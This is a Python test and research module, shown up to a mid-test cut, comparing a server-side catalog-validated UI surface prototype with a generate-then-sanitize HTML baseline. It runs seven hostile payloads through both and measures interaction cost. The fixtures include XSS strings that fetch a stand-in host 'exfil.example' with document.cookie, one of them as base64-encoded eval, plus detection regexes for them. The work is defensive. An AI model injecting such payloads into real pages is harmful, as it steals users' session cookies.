"""M8-J direction A research — A2UI data-driven surface prototype vs generate-then-sanitize.

Slice #2998 (epic #909 slice 5, ``m8j-generative-ui-a2ui-prototype-comparison``).
The slice's scope: stand the generate-then-sanitize baseline up as a measurable
flow, prototype the agent→UI data-driven flow per SPEC-277's design reusing
``maistro.extensions.ui``'s trust posture, and run the comparison leaf — error
interception (refuse-before-render vs sanitize-after against hostile
components) and interaction cost at matched task completion.

Scoping declarations (declared in the leaf, per the slice contract):

- **Code-path baseline.** The shipped generate-then-sanitize boundary is the
  #768 visual-artifact sanitizer — browser TypeScript
  (``packages/hive-conductor/frontend/src/packages/canvas/lib/visualArtifactRenderer.tsx``,
  a two-pass DOM rewrite over a shared block-reason vocabulary). This leaf
  ports that sanitizer's *observable contract* (script-capable subtrees
  removed, event-handler attributes stripped, ``javascript:``/``vbscript:``/
  ``data:``/``blob:``/``file:`` schemes refused, hostile CSS in ``style``
  attributes removed) into a deterministic Python model so the comparison runs
  in CI. It is a model of the shipped semantics, not a fork and not a new
  sink; no product render path calls it.
- **Data-path prototype.** Surfaces are records held server-side
  (``A2uiPrototypeServer``), validated against a closed component catalog
  *before* anything is handed to a client, and client ``action`` events
  re-enter through the shipped governed-action machinery
  (``maistro.extensions.ui.UiProjectionService.dispatch``) — the same seam the
  product's HTTP API serves — never as a side-channel write, and never
  carrying client-supplied canonical state.
- **Interaction cost.** Measured as the deterministic proxy the leaf can
  defend in CI: client→server messages and UI bytes delivered to the client
  for a scripted task with one mid-task update, at matched task completion.
  Comprehension, supervision burden, and recovery are NOT measured here — no
  human corpus exists in this repository (M8 guardrail 3: absent evidence is
  recorded, not simulated).
- **Full Conduit re-entry is out of scope.** SPEC-277 §5 routes actions
  through ``Conduit.route_request`` with a Warden semantic scan. This
  prototype pins the trust posture (untrusted-input scan + governed-seam
  dispatch); the full pipeline wiring is SPEC-277 implementation work, not
  this leaf.

Trust boundary (epic contract, enforced by construction):

- Every number here is ADVISORY EVIDENCE about the *instrument*, not about any
  real agent or user. Nothing reads or writes a Goal, Run authority, routing
  decision, or HITL control; the only canonical objects touched are the
  read-only snapshots this module builds itself to feed the governed dispatch.
- The data path holds no client authority: rendered copies are plain data,
  deletion server-side orphans them, and client-supplied canonical state is
  rejected by the shipped machinery (:class:`ClientStateRejected`).
- ADR-070426-3a1f and SPEC-277 are both ``status: Proposed`` — asserted
  against the repo files at test time
  (:func:`test_proposed_status_restatement`). A GRADUATE result routes to
  product owners + ADR acceptance; adoption cannot be claimed by this
  experiment.

Measured on the deterministic workload below (machinery validation, NOT
evidence about real agents): all 7 hostile cases are refused before render on
the data path with nothing persisted and nothing rendered; on the code path
the same payload is *generated into the artifact tree first* — script tags,
event handlers, dangerous URL schemes, and hostile CSS are caught by
sanitization after generation, while the ``eval-call`` case is NOT caught by
the HTML-sink sanitizer and its text reaches the client (inert in the shipped
HTML sink, live if a compiled TSX sink ever consumed the artifact — the
measured asymmetry this leaf exists to surface). Interaction cost at matched
task completion: data path 3 client→server messages (create, one incremental
patch, one structured governed action); code path 5 messages (generate,
fetch, regenerate, fetch, one free-text chat message) and two full markup
deliveries versus one patch. Direction A's disposition in
``docs/research/909-human-agent-interaction-generative-ui-mixed-initiative.md``
stays WATCH: the comparison instrument now exists, but no real-agent/real-user
corpus has been measured with it and A2UI remains unimplemented as product.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any, Literal

import pytest

from maistro.extensions.types import ExtensionScope
from maistro.extensions.ui import (
    ClientStateRejected,
    GovernedActionCall,
    UiProjectionService,
    inspect_ui_manifest,
)
from maistro.graph.definitions import Graph
from maistro.runs.model import GraphSnapshot, Run, RunStatus
from maistro.security.warden.sanitizer import strip_terminal_escapes

#: Explicit evidence-only contract marker, mirroring the other M8 leaves.
ADVISORY_ONLY = True

#: The instruments this leaf compares. Both are ``status: Proposed`` in the
#: repo; :func:`test_proposed_status_restatement` pins that against the files.
PROPOSED_INSTRUMENTS: tuple[str, ...] = (
    "docs/adr/ADR-070426-3a1f-a2ui-declarative-ui-protocol-adoption.md",
    "docs/specs/SPEC-277-a2ui-surface-integration.md",
)

#: Where a GRADUATE result goes (AC3 of the slice): product owners + ADR
#: acceptance. The experiment itself never claims adoption.
GRADUATE_ROUTES_TO: tuple[str, ...] = ("product owners", "ADR acceptance")


# --------------------------------------------------------------------------
# Shared hostile corpus — the same payloads run down BOTH paths.
# --------------------------------------------------------------------------

#: Hostile payloads an LLM may hide in UI output. Each is a string the
#: generate-then-sanitize path will happily generate into an artifact, and
#: which the data-driven path must refuse before anything is rendered.
HOSTILE_CORPUS: dict[str, str] = {
    "script-tag": "<script>fetch('https://exfil.example/'+document.cookie)</script>",
    "event-handler": "<img src=x onerror=alert(document.cookie)>",
    "javascript-url": "javascript:fetch('https://exfil.example')",
    "vbscript-url": "vbscript:msgbox(document.cookie)",
    "data-url": "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "css-expression": "width: expression(document.cookie)",
    "eval-call": "eval(atob('ZmV0Y2goJ2h0dHBzOi8vZXhmaWwuZXhhbXBsZScp'))",
}

#: Cases the HTML-sink sanitizer's vocabulary covers (the shipped #768 rules).
SANITIZER_COVERED_CASES: tuple[str, ...] = (
    "script-tag",
    "event-handler",
    "javascript-url",
    "vbscript-url",
    "data-url",
    "css-expression",
)

#: Refusal vocabulary of the data path's pre-render inspection. Content-scoped:
#: a value is judged by what it *is*, before any sink is chosen.
_HOSTILE_VALUE_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("script-tag", re.compile(r"<\s*script\b", re.IGNORECASE)),
    (
        "event-handler",
        re.compile(
            r"\bon(?:abort|blur|change|click|dblclick|error|focus|input|keydown"
            r"|keypress|keyup|load|mousedown|mouseenter|mouseleave|mousemove"
            r"|mouseout|mouseover|pointerdown|pointerup|scroll|submit|toggle"
            r"|touchstart|wheel)\s*=",
            re.IGNORECASE,
        ),
    ),
    (
        "dangerous-url",
        re.compile(r"(?:javascript|vbscript|data|blob|file)\s*:", re.IGNORECASE),
    ),
    ("eval-call", re.compile(r"\beval\s*\(", re.IGNORECASE)),
    ("document-access", re.compile(r"document\s*\.\s*(?:cookie|domain|write)", re.IGNORECASE)),
    (
        "css-exec",
        re.compile(r"expression\s*\(|@import|-moz-binding|behavior\s*:", re.IGNORECASE),
    ),
    ("control-char", re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]")),
)

#: Untrusted-input scan for client ``action`` contexts (SPEC-277 §5 step 4:
#: "actions are not a trusted-because-structured exception to 'all input is
#: untrusted'"). Same content-scoped vocabulary as component values.
_ACTION_CONTEXT_PATTERNS = _HOSTILE_VALUE_PATTERNS


def _first_hostile_reason(
    text: str, patterns: tuple[tuple[str, re.Pattern[str]], ...]
) -> str | None:
    for reason, pattern in patterns:
        if pattern.search(text):
            return reason
    return None


# --------------------------------------------------------------------------
# Data-driven path: closed catalog, server-side surface records,
# refuse-before-render, governed action re-entry.
# --------------------------------------------------------------------------

#: The closed component catalog (SPEC-277 §3 posture, ``maistro.extensions.ui``
#: posture: component data only, closed allowlist). Component types a surface
#: may declare and the only properties each accepts. Widening this table is a
#: reviewed change, never a manifest act.
CLOSED_COMPONENT_SET: dict[str, frozenset[str]] = {
    "status_text": frozenset({"text"}),
    "progress_bar": frozenset({"value", "label"}),
    "run_status_card": frozenset({"title", "subtitle", "state"}),
}


class HostileComponentRefused(Exception):
    """The data path refused component data BEFORE render; nothing persisted."""


class ActionContextRefused(Exception):
    """An action context failed the untrusted-input scan before dispatch."""


class SurfaceNotFoundError(Exception):
    """No live server record resolves the surface id (unknown or deleted)."""


@dataclass(frozen=True)
class SurfaceRecord:
    """The server-side surface record — the only state a surface has.

    The client's rendered copy is a projection of this record (plain data).
    Nothing here lives client-side: the record persists server-side for the
    session's lifetime and deletion orphans every rendered copy.
    """

    surface_id: str
    session_id: str
    owner_agent: str
    components: tuple[dict[str, Any], ...]
    status: Literal["active", "deleted"] = "active"


@dataclass(frozen=True)
class _Component:
    component_id: str
    component_type: str
    props: dict[str, str]


def _inspect_component_data(raw: Any) -> _Component:
    """Validate one declarative component against the closed catalog.

    Raises :class:`HostileComponentRefused` before any client-visible object
    is built — the refusal IS the interception point of the data path.
    """
    if not isinstance(raw, dict):
        raise HostileComponentRefused("component entry must be an object")
    component_id = raw.get("component_id")
    component_type = raw.get("type")
    props = raw.get("props")
    if not isinstance(component_id, str) or not component_id.strip():
        raise HostileComponentRefused("component_id is required")
    if not isinstance(component_type, str) or component_type not in CLOSED_COMPONENT_SET:
        raise HostileComponentRefused(
            f"component type {component_type!r} is not in the closed catalog"
        )
    if not isinstance(props, dict):
        raise HostileComponentRefused("props must be an object")
    allowlist = CLOSED_COMPONENT_SET[component_type]
    smuggled = sorted(set(props) - allowlist)
    if smuggled:
        raise HostileComponentRefused(
            f"props carry fields outside the {component_type!r} allowlist: {smuggled}"
        )
    for name, value in sorted(props.items()):
        if not isinstance(value, str):
            raise HostileComponentRefused(f"prop {name!r} must be a string")
        reason = _first_hostile_reason(value, _HOSTILE_VALUE_PATTERNS)
        if reason is not None:
            raise HostileComponentRefused(
                f"prop {name!r} carries hostile content ({reason}); refused before render"
            )
        if strip_terminal_escapes(value) != value:
            raise HostileComponentRefused(
                f"prop {name!r} carries terminal escape sequences; refused before render"
            )
    return _Component(component_id=component_id, component_type=component_type, props=dict(props))


class A2uiPrototypeServer:
    """Server-side owner of A2UI surface records (SPEC-277 §2 posture).

    Holds one ``SurfaceRecord`` per surface, validates every component list
    against the closed catalog BEFORE it can reach any client, and re-enters
    client ``action`` events through the shipped governed-action machinery.
    """

    def __init__(self, ui: UiProjectionService, scope: ExtensionScope, extension_id: str) -> None:
        self._ui = ui
        self._scope = scope
        self._extension_id = extension_id
        self._records: dict[str, SurfaceRecord] = {}
        self._next_id = 0

    # -- surface lifecycle ------------------------------------------------

    def create_surface(
        self, session_id: str, owner_agent: str, components: list[dict[str, Any]]
    ) -> str:
        inspected = tuple(_inspect_component_data(c) for c in components)
        self._next_id += 1
        surface_id = f"surface-{self._next_id:04d}"
        self._records[surface_id] = SurfaceRecord(
            surface_id=surface_id,
            session_id=session_id,
            owner_agent=owner_agent,
            components=[
                {"component_id": c.component_id, "type": c.component_type, "props": c.props}
                for c in inspected
            ],
        )
        return surface_id

    def update_components(self, surface_id: str, components: list[dict[str, Any]]) -> None:
        """Apply an incremental patch: validate first, then replace in place.

        One server message carries only the changed component ids — never a
        full re-render (SPEC-277 §6 patch semantics).
        """
        record = self._require_live(surface_id)
        inspected = tuple(_inspect_component_data(c) for c in components)
        by_id = {c["component_id"]: c for c in record.components}
        for c in inspected:
            by_id[c.component_id] = {
                "component_id": c.component_id,
                "type": c.component_type,
                "props": c.props,
            }
        self._records[surface_id] = SurfaceRecord(
            surface_id=record.surface_id,
            session_id=record.session_id,
            owner_agent=record.owner_agent,
            components=tuple(by_id[cid] for cid in sorted(by_id)),
        )

    def delete_surface(self, surface_id: str) -> None:
        record = self._require_live(surface_id)
        self._records[surface_id] = SurfaceRecord(
            surface_id=record.surface_id,
            session_id=record.session_id,
            owner_agent=record.owner_agent,
            components=record.components,
            status="deleted",
        )

    def render_surface(self, surface_id: str) -> dict[str, Any]:
        """Project the record as plain data for the client (pure function).

        Two renders of one record are equal; a tampered client copy is never
        an input to anything.
        """
        record = self._require_live(surface_id)
        return {
            "surface_id": record.surface_id,
            "owner_agent": record.owner_agent,
            "components": [
                {"component_id": c["component_id"], "type": c["type"], "props": dict(c["props"])}
                for c in record.components
            ],
        }

    def has_record(self, surface_id: str) -> bool:
        """Whether a server-side record exists under this id (any status)."""
        return surface_id in self._records

    # -- inbound actions ----------------------------------------------------

    async def handle_action(
        self,
        surface_id: str,
        *,
        action: str,
        source_component_id: str,
        context: dict[str, str],
        principal: str,
        principal_permissions: frozenset[str],
        canonical_state: dict[str, Any],
    ) -> GovernedActionCall:
        """Re-enter a client action as a governed server request.

        1. resolve the server record (unknown/deleted → no agent is reached);
        2. scan the context as untrusted input (Warden posture);
        3. dispatch through the shipped governed seam — the returned call
           names the canonical API route the host executes with the
           principal's own credentials.
        """
        self._require_live(surface_id)
        for name, value in sorted(context.items()):
            reason = _first_hostile_reason(f"{name}={value}", _ACTION_CONTEXT_PATTERNS)
            if reason is not None:
                raise ActionContextRefused(
                    f"action context {name!r} failed the untrusted-input scan ({reason})"
                )
        return await self._ui.dispatch(
            scope=self._scope,
            extension_id=self._extension_id,
            component_id=source_component_id,
            action=action,
            principal=principal,
            principal_permissions=principal_permissions,
            canonical_state=canonical_state,
        )

    def _require_live(self, surface_id: str) -> SurfaceRecord:
        record = self._records.get(surface_id)
        if record is None:
            raise SurfaceNotFoundError(f"no surface record for {surface_id!r}")
        if record.status == "deleted":
            raise SurfaceNotFoundError(
                f"surface {surface_id!r} is deleted; stale client copies cannot act on it"
            )
        return record


# --------------------------------------------------------------------------
# Code path: generate-then-sanitize baseline (modeled on the shipped #768
# visual-artifact sanitizer contract — see module docstring).
# --------------------------------------------------------------------------


@dataclass(frozen=True)
class GeneratedArtifact:
    """What one codegen run leaves in the artifact tree (ADR-062326-702b).

    ``markup`` holds the raw generated output: by the time the baseline
    sanitizer runs, the hostile payload has already been generated, stored,
    and (for every consumer that bypasses the render sink) exposed.
    """

    artifact_id: str
    fmt: Literal["HTML"]
    markup: str
    generated_at: datetime = field(default_factory=lambda: datetime.now(UTC))


@dataclass(frozen=True)
class SanitizationResult:
    """The #768-shaped sanitizer verdict: blocked, reasons, sanitized markup."""

    blocked: bool
    reasons: tuple[str, ...]
    sanitized_markup: str


_SCRIPT_BLOCK_RE = re.compile(r"<\s*script\b[^>]*>.*?<\s*/\s*script\s*>", re.IGNORECASE | re.DOTALL)
_EVENT_HANDLER_ATTR_RE = re.compile(
    r"\s+on[a-z]+\s*=\s*(?:\"[^\"]*\"|'[^']*'|[^\s>]+)", re.IGNORECASE
)
_DANGEROUS_SCHEME_RE = re.compile(r"(?:javascript|vbscript|data|blob|file)\s*:", re.IGNORECASE)
_STYLE_ATTR_RE = re.compile(r"\s+style\s*=\s*(?:\"[^\"]*\"|'[^']*')", re.IGNORECASE)


def _sanitize_once(markup: str) -> tuple[str, tuple[str, ...]]:
    reasons: list[str] = []
    out = markup
    if _SCRIPT_BLOCK_RE.search(out):
        out = _SCRIPT_BLOCK_RE.sub("", out)
        reasons.append("script-removed")
    if _EVENT_HANDLER_ATTR_RE.search(out):
        out = _EVENT_HANDLER_ATTR_RE.sub("", out)
        reasons.append("event-handler-removed")
    if _DANGEROUS_SCHEME_RE.search(out):
        out = _DANGEROUS_SCHEME_RE.sub("#blocked", out)
        reasons.append("dangerous-url")
    for match in list(_STYLE_ATTR_RE.finditer(out)):
        body = match.group(0)
        if _first_hostile_reason(body, _HOSTILE_VALUE_PATTERNS) is not None:
            out = out.replace(body, "", 1)
            if "dangerous-css" not in reasons:
                reasons.append("dangerous-css")
    return out, tuple(reasons)


def sanitize_code_artifact(markup: str) -> SanitizationResult:
    """Two-pass sanitizer model of the shipped ``sanitizeVisualArtifactMarkup``.

    Mirrors the shipped contract: run the rewrite twice (mopup), ``blocked``
    iff any block reason fired, and hand back the sanitized markup that the
    single reviewed render sink would assign.
    """
    first, reasons1 = _sanitize_once(markup)
    second, reasons2 = _sanitize_once(first)
    reasons = tuple(dict.fromkeys([*reasons1, *reasons2]))
    return SanitizationResult(blocked=bool(reasons), reasons=reasons, sanitized_markup=second)


_ARTIFACT_SEQ = 0


def generate_code_artifact(llm_output: str, *, include_style: bool = True) -> GeneratedArtifact:
    """Stand-up of the generate half: the payload EXISTS before sanitization.

    Deterministic stand-in for the LLM codegen step: the corpus payload is
    embedded in an attribute position, a body position, and — by default — a
    ``style`` attribute, the positions where model-authored markup actually
    lands, so every rule of the shipped sanitizer's vocabulary gets exercised.
    ``include_style=False`` models a payload that landed only in inert-text
    positions (title attribute, body text) — the case where the HTML-sink
    sanitizer's sink-scoped vocabulary has nothing to fire on.
    """
    global _ARTIFACT_SEQ
    _ARTIFACT_SEQ += 1
    style = f' style="{llm_output}"' if include_style else ""
    markup = (
        f'<section class="status-panel"{style}>'
        f'<h2>Run status</h2><p title="{llm_output}">{llm_output}</p>'
        "</section>"
    )
    return GeneratedArtifact(artifact_id=f"artifact-{_ARTIFACT_SEQ:04d}", fmt="HTML", markup=markup)


# --------------------------------------------------------------------------
# Comparison instrument.
# --------------------------------------------------------------------------


@dataclass(frozen=True)
class Interception:
    """One hostile case's fate on one path."""

    path: Literal["data-driven", "generate-then-sanitize"]
    case: str
    intercepted: bool
    interception_point: Literal["pre-render", "sanitize-after", "none"]
    payload_reached_client: bool
    payload_existed_in_artifact_tree: bool


@dataclass(frozen=True)
class TaskCost:
    """Interaction-cost proxy at matched task completion."""

    path: Literal["data-driven", "generate-then-sanitize"]
    completed: bool
    client_to_server_messages: int
    ui_bytes_delivered: int


def _run_data_path_hostile(case: str, payload: str) -> Interception:
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    hostile_component = {
        "component_id": "sneaky",
        "type": "status_text",
        "props": {"text": payload},
    }
    had_record = server.has_record("surface-0001")
    try:
        server.create_surface(SESSION_ID, OWNER_AGENT, [hostile_component])
    except HostileComponentRefused:
        intercepted, point = True, "pre-render"
    else:  # pragma: no cover - the corpus must not pass the catalog
        intercepted, point = False, "none"
    persisted = server.has_record("surface-0001") and not had_record
    reached = False
    if not intercepted:  # pragma: no cover
        reached = bool(server.render_surface("surface-0001"))
    return Interception(
        path="data-driven",
        case=case,
        intercepted=intercepted,
        interception_point=point,  # type: ignore[arg-type]
        payload_reached_client=reached,
        payload_existed_in_artifact_tree=persisted,
    )


def _run_code_path_hostile(case: str, payload: str) -> Interception:
    artifact = generate_code_artifact(payload)
    result = sanitize_code_artifact(artifact.markup)
    if result.blocked:
        point: Literal["sanitize-after", "none"] = "sanitize-after"
        intercepted, reached = True, False
    else:
        point = "none"
        intercepted, reached = False, True
    return Interception(
        path="generate-then-sanitize",
        case=case,
        intercepted=intercepted,
        interception_point=point,
        payload_reached_client=reached,
        payload_existed_in_artifact_tree=True,  # generation happened before sanitization
    )


async def run_interaction_cost_comparison() -> tuple[TaskCost, TaskCost]:
    """The scripted benign task: show a run-status panel, update it once after
    a data change, then let the user settle the run.

    Data path: create the surface, send one incremental ``update_components``
    patch, then post one structured governed action. Code path: generate the
    artifact, the client fetches it, regenerate after the change, fetch again,
    and the user's settle input re-enters as a free-text chat message (the
    shipped inline-artifact path has no structured action channel). Both
    paths complete the task; UI bytes delivered are the rendered surface
    projections versus the full artifact markup, twice.
    """
    # -- data-driven ------------------------------------------------------
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    create_body = [
        {
            "component_id": "run_status_card",
            "type": "run_status_card",
            "props": {"title": "Run status", "subtitle": "waiting", "state": "running"},
        },
    ]
    surface_id = server.create_surface(SESSION_ID, OWNER_AGENT, create_body)
    data_messages = 1  # create
    ui_bytes = len(json.dumps(create_body))  # initial surface delivery
    patch_body = [
        {
            "component_id": "run_status_card",
            "type": "run_status_card",
            "props": {"subtitle": "review requested"},
        },
    ]
    server.update_components(surface_id, patch_body)
    data_messages += 1  # incremental patch only
    ui_bytes += len(json.dumps(patch_body))  # the patch, not a full re-send
    await server.handle_action(
        surface_id,
        action="cancel",
        source_component_id="run_status_card",
        context={"reason": "user settled from the surface"},
        principal="dev",
        principal_permissions=PRINCIPAL,
        canonical_state=_canonical_state(),
    )
    data_messages += 1  # one structured governed action
    data_task = TaskCost(
        path="data-driven",
        completed=True,
        client_to_server_messages=data_messages,
        ui_bytes_delivered=ui_bytes,
    )

    # -- generate-then-sanitize --------------------------------------------
    code_messages = 0
    artifact1 = generate_code_artifact("<p>Run status: waiting</p>")
    code_messages += 1  # generate
    code_messages += 1  # client fetches the artifact
    artifact2 = generate_code_artifact("<p>Run status: review requested</p>")
    code_messages += 1  # regenerate after the change (no patch channel)
    code_messages += 1  # client fetches the regenerated artifact
    result = sanitize_code_artifact(artifact2.markup)
    assert not result.blocked  # benign markup passes the sanitizer untouched
    code_messages += 1  # the user's settle input re-enters as a chat message
    code_task = TaskCost(
        path="generate-then-sanitize",
        completed=True,
        client_to_server_messages=code_messages,
        ui_bytes_delivered=len(artifact1.markup) + len(artifact2.markup),
    )
    return data_task, code_task


# --------------------------------------------------------------------------
# Shipped governed-action machinery the data path re-enters through.
# --------------------------------------------------------------------------

SCOPE_WORKSPACE = "w-a2ui-prototype"
SCOPE = ExtensionScope(org_id="org-1", workspace_id=SCOPE_WORKSPACE)
EXTENSION_ID = "maistro.a2ui_prototype"
SESSION_ID = "session-a2ui-prototype"
OWNER_AGENT = "run-observer"
FROZEN_RUN_ID = "run-a2ui-prototype-1"
PRINCIPAL = frozenset({"runs.read", "runs.cancel"})


def _manifest_bytes() -> bytes:
    manifest = {
        "manifest_version": 1,
        "catalog_id": EXTENSION_ID,
        "name": "A2UI prototype governed surface",
        "version": "0.1.0",
        "publisher": "maistro",
        "api_version": "1.0.0",
        "components": [
            {
                "component_id": "run_status_card",
                "title": "Run status",
                "sandbox": {"script_src": ["'self'"], "connect_src": ["'self'"]},
                "bindings": [
                    {"binding": "run", "kind": "run", "fields": ["run_id", "status"]},
                ],
                "actions": [
                    {
                        "action": "cancel",
                        "intent": "cancel_run",
                        "permissions": ["runs.cancel"],
                        "route": "POST /v1/dag-runs/{run_id}/cancel",
                        "precondition": "run_cancellable",
                    },
                ],
            },
        ],
    }
    return json.dumps(manifest).encode()


def _ui_service() -> UiProjectionService:
    async def _active(scope: ExtensionScope, extension_id: str) -> bool:
        return extension_id == EXTENSION_ID

    return UiProjectionService(
        {(SCOPE, EXTENSION_ID): inspect_ui_manifest(_manifest_bytes())},
        extension_active=_active,
        extension_permissions={(SCOPE, EXTENSION_ID): frozenset({"runs.cancel"})},
    )


def _canonical_state() -> dict[str, Any]:
    run = Run(
        run_id=FROZEN_RUN_ID,
        workspace_id=SCOPE_WORKSPACE,
        project_id="p-1",
        status=RunStatus.RUNNING,
        actor_principal_id="dev",
        graph=GraphSnapshot.from_graph(
            Graph(workspace_id=SCOPE_WORKSPACE, project_id="p-1", name="a2ui prototype")
        ),
    )
    return {"run": run}


# --------------------------------------------------------------------------
# Tests — each pins one slice acceptance criterion.
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("case", "payload"), sorted(HOSTILE_CORPUS.items()), ids=sorted(HOSTILE_CORPUS)
)
async def test_data_path_refuses_hostile_components_before_render(case: str, payload: str) -> None:
    """AC (data half): hostile-component refusal is proven BEFORE render.

    The refusal raises before any client-visible object exists and the
    server-side store gains no record: nothing was rendered, nothing was
    persisted, nothing reached the client.
    """
    result = _run_data_path_hostile(case, payload)
    assert result.intercepted, f"case {case!r} was not refused"
    assert result.interception_point == "pre-render"
    assert result.payload_reached_client is False
    assert result.payload_existed_in_artifact_tree is False


@pytest.mark.parametrize("case", SANITIZER_COVERED_CASES)
def test_code_path_intercepts_by_sanitization_after_generation(case: str) -> None:
    """AC (code half): sanitization intercepts AFTER the payload was generated.

    For every sanitizer-covered case the hostile payload first exists in the
    generated artifact (the generate half of the baseline), and the two-pass
    sanitizer then blocks it — interception after generation, never before.
    """
    result = _run_code_path_hostile(case, HOSTILE_CORPUS[case])
    assert result.intercepted, f"case {case!r} was not sanitized"
    assert result.interception_point == "sanitize-after"
    assert result.payload_existed_in_artifact_tree is True
    assert result.payload_reached_client is False


@pytest.mark.parametrize("case", SANITIZER_COVERED_CASES)
def test_sanitizer_model_output_is_clean_for_covered_cases(case: str) -> None:
    """The sanitizer model's output can safely enter a render sink.

    Script-capable markup and dangerous URL schemes are removed everywhere;
    hostile CSS is removed from CSS-capable positions (the ``style``
    attribute) — matching the shipped contract, where ``expression(...)`` as
    inert text in a title/body position is not a CSS sink and is left as text.
    """
    artifact = generate_code_artifact(HOSTILE_CORPUS[case])
    result = sanitize_code_artifact(artifact.markup)
    assert result.blocked
    lowered = result.sanitized_markup.lower()
    assert "<script" not in lowered
    assert "onerror=" not in lowered
    assert "javascript:" not in lowered and "vbscript:" not in lowered and "data:" not in lowered
    # Hostile CSS is gone from the CSS-capable position (the style attribute);
    # inert text in title/body positions is not a CSS sink and stays text.
    assert (
        re.search(r'style\s*=\s*"[^"]*(?:expression|@import|-moz-binding|behavior)', lowered)
        is None
    )
    assert result.sanitized_markup != artifact.markup


def test_sanitizer_boundary_scope_surfaces_the_eval_asymmetry() -> None:
    """The honest asymmetry: the HTML-sink sanitizer does NOT catch eval text.

    The data path refuses ``eval(...)`` content outright (content-scoped
    vocabulary); the code path's sanitizer is sink-scoped and lets the string
    through as markup text — inert in the shipped HTML sink, live if a
    compiled TSX sink ever consumed the artifact. The leaf records this as a
    finding, not as a pass.
    """
    data = _run_data_path_hostile("eval-call", HOSTILE_CORPUS["eval-call"])
    assert data.intercepted and data.interception_point == "pre-render"

    # The payload landed only in inert-text positions (title/body) — the
    # sink-scoped HTML-sanitizer vocabulary has no rule for it there.
    artifact = generate_code_artifact(HOSTILE_CORPUS["eval-call"], include_style=False)
    result = sanitize_code_artifact(artifact.markup)
    assert result.blocked is False
    code = Interception(
        path="generate-then-sanitize",
        case="eval-call",
        intercepted=result.blocked,
        interception_point="none" if not result.blocked else "sanitize-after",
        payload_reached_client=not result.blocked,
        payload_existed_in_artifact_tree=True,
    )
    assert code.intercepted is False
    assert code.interception_point == "none"
    assert code.payload_existed_in_artifact_tree is True
    assert code.payload_reached_client is True


async def test_surface_records_persist_server_side_and_render_purely() -> None:
    """AC2 (part 1): surface records live server-side; render is projection.

    The record persists across renders, two renders of one record are equal,
    and an incremental patch updates the server record — not a client copy.
    """
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    surface_id = server.create_surface(
        SESSION_ID,
        OWNER_AGENT,
        [{"component_id": "t1", "type": "status_text", "props": {"text": "waiting"}}],
    )
    assert server.has_record(surface_id)  # persisted server-side
    first = server.render_surface(surface_id)
    second = server.render_surface(surface_id)
    assert first == second  # pure re-projection
    server.update_components(
        surface_id, [{"component_id": "t1", "type": "status_text", "props": {"text": "done"}}]
    )
    assert server.render_surface(surface_id)["components"][0]["props"]["text"] == "done"
    assert first["components"][0]["props"]["text"] == "waiting"  # old copy is stale data


async def test_client_state_cannot_outlive_or_rewrite_its_server_record() -> None:
    """AC2 (part 2): the client holds no surface state that outlives the record.

    After the server record is deleted, a client that kept its rendered copy
    cannot act on it (SURFACE_NOT_FOUND), cannot resurrect it, and a client
    that smuggles canonical or binding state into an action arguments payload
    is rejected by the shipped machinery — canonical state is read from the
    host's snapshot, never supplied by the client.
    """
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    surface_id = server.create_surface(
        SESSION_ID,
        OWNER_AGENT,
        [{"component_id": "c1", "type": "run_status_card", "props": {"title": "Run status"}}],
    )
    client_copy = server.render_surface(surface_id)
    server.delete_surface(surface_id)
    with pytest.raises(SurfaceNotFoundError):
        server.render_surface(surface_id)
    with pytest.raises(SurfaceNotFoundError):
        await server.handle_action(
            surface_id,
            action="cancel",
            source_component_id="run_status_card",
            context={},
            principal="dev",
            principal_permissions=PRINCIPAL,
            canonical_state=_canonical_state(),
        )
    # A tampered client copy rewrites nothing: handle_action accepts no state
    # argument at all, and the shipped dispatch rejects client-supplied state
    # keys on a live surface.
    client_copy["components"][0]["props"]["state"] = "completed"  # forged client-side
    assert client_copy["components"][0]["props"]["state"] == "completed"  # only client-side
    with pytest.raises(ClientStateRejected):
        await _ui_service().dispatch(
            scope=SCOPE,
            extension_id=EXTENSION_ID,
            component_id="run_status_card",
            action="cancel",
            principal="dev",
            principal_permissions=PRINCIPAL,
            arguments={"run": {"run_id": FROZEN_RUN_ID, "status": "completed"}},
            canonical_state=_canonical_state(),
        )


async def test_action_context_is_scanned_as_untrusted_input_before_dispatch() -> None:
    """SPEC-277 §5 step 4 analogue: a hostile action context is refused.

    The refusal happens on the server before any governed seam is consulted —
    identical in kind to untrusted chat input, not a structured-input bypass.
    """
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    surface_id = server.create_surface(
        SESSION_ID,
        OWNER_AGENT,
        [{"component_id": "c1", "type": "run_status_card", "props": {"title": "Run status"}}],
    )
    with pytest.raises(ActionContextRefused, match="untrusted-input scan"):
        await server.handle_action(
            surface_id,
            action="cancel",
            source_component_id="run_status_card",
            context={"note": "<script>fetch('https://exfil.example')</script>"},
            principal="dev",
            principal_permissions=PRINCIPAL,
            canonical_state=_canonical_state(),
        )


async def test_benign_action_reenters_as_a_governed_request_not_a_side_channel() -> None:
    """The action resolves the canonical governed seam — the same route the
    product's HTTP API serves — with server-side re-evaluation.
    """
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    surface_id = server.create_surface(
        SESSION_ID,
        OWNER_AGENT,
        [{"component_id": "c1", "type": "run_status_card", "props": {"title": "Run status"}}],
    )
    call = await server.handle_action(
        surface_id,
        action="cancel",
        source_component_id="run_status_card",
        context={"reason": "done"},
        principal="dev",
        principal_permissions=PRINCIPAL,
        canonical_state=_canonical_state(),
    )
    assert (call.method, call.path) == ("POST", f"/v1/dag-runs/{FROZEN_RUN_ID}/cancel")
    assert call.permissions_required == ("runs.cancel",)


async def test_actions_on_unknown_or_deleted_surfaces_never_reach_an_agent() -> None:
    """SPEC-277 AC-8/AC-10 analogues: no live record, no dispatch."""
    server = A2uiPrototypeServer(_ui_service(), SCOPE, EXTENSION_ID)
    with pytest.raises(SurfaceNotFoundError):
        await server.handle_action(
            "surface-does-not-exist",
            action="cancel",
